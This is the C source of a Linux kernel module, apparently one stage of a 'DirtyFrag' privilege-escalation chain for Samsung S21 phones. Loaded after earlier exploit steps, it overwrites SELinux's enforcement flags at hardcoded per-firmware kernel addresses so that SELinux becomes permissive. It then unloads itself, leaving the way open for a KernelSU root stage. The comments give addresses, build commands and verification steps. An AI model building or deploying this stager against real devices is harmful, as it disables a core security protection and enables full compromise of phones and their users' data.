/* df_stager: minimal SELinux-permissive stager (Samsung o1s, 5.4.242).
 *
 * Role in the DirtyFrag chain (cf. DFRoot): loaded via finit_module from
 * a uid-0 context (vendor_modprobe) AFTER page-cache writes; clears
 * selinux_state.enforcing, then unloads itself via -E2BIG (write persists).
 * The KernelSU .ko + ksud (already staged) are the SECOND stage.
 *
 * Deliberately import-free (besides module_layout): selinux_state is a raw
 * vmlinux address (KASLR slide=0 on this device), so no kallsyms/
 * sprint_symbol dependency and NO symbol CRC exposure - insmod needs only
 * a matching vermagic string.
 *
 * That address is PER BUILD and comes from the firmware profile
 * (scripts/firmware.conf -> KCFLAGS -DS21_SELINUX_STATE_ADDR=...).
 * A guessed value is a store into arbitrary kernel memory, so this module
 * refuses to build until the profile has a measured one:
 *   G9910ZHSGHZB1 (SM-G9910) -> 0xffffffc013285000, measured from the
 *                               build's own Image (enforcing int too).
 *   G991BXXSJHZC2 (SM-G991B) -> 0xffffffc011f69518 (audited).
 *
 * Build (tree matching the profile at $KDIR, clang-11):
 *   make -C dfmod KDIR=/path/to/kernel-<PDA>
 * Verify: modinfo df_stager.ko | grep vermagic
 *   (expect the profile's vermagic, e.g.
 *    5.4.274-qgki-30957850-abG9910ZHSGHZB1 SMP preempt mod_unload modversions aarch64)
 */
#include <linux/errno.h>
#include <linux/init.h>
#include <linux/module.h>
#include <linux/types.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("IonStack_S21");
MODULE_DESCRIPTION("DirtyFrag SELinux permissive stager (S21 5.4)");

#ifndef S21_SELINUX_STATE_ADDR
#error "S21_SELINUX_STATE_ADDR is not set: df_stager stores through a raw vmlinux address. Measure selinux_state in this build's Image and fill it into scripts/firmware.conf (README: Porting to another firmware)."
#endif

/* <profile> vmlinux: selinux_state (leading bytes are disabled/enforcing) */
#define SELINUX_STATE_ADDR ((unsigned long)S21_SELINUX_STATE_ADDR)

static int __init dfstager_init(void)
{
	volatile unsigned char *state = (volatile unsigned char *)SELINUX_STATE_ADDR;

	/* Layout-agnostic: the leading bytes of selinux_state are the booleans
	 * (DEVELOP/__randomize_layout builds order `disabled`/`enforcing`
	 * differently). Clear both; clearing only byte 0 can leave SELinux
	 * reporting "disabled" instead of permissive. */
	state[0] = 0;
	state[1] = 0;
#ifdef S21_SELINUX_ENFORCING_ADDR
	/* This build also keeps the global int that /sys/fs/selinux/enforce
	 * reads (same one df_self clears); no import needed, raw address. */
	*(volatile int *)((unsigned long)S21_SELINUX_ENFORCING_ADDR) = 0;
#endif
	__asm__ volatile("dsb sy" ::: "memory");
	/* Unload trick: the write persists, the module goes away. */
	return -E2BIG;
}

/* No module_exit: we never unload cleanly. */
module_init(dfstager_init);
